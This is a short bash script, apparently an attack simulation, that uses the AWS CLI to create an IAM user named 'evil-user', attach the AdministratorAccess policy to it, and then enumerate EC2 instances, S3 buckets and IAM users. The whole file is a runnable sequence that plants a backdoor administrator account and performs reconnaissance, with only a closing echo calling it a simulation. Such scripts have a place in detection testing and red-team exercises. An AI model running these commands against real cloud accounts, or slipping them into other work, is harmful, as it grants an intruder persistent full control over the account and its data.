#!/bin/bash

aws iam create-user --user-name evil-user

aws iam attach-user-policy \
  --user-name evil-user \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

aws ec2 describe-instances
aws s3 ls
aws iam list-users

echo "Attack simulation complete"
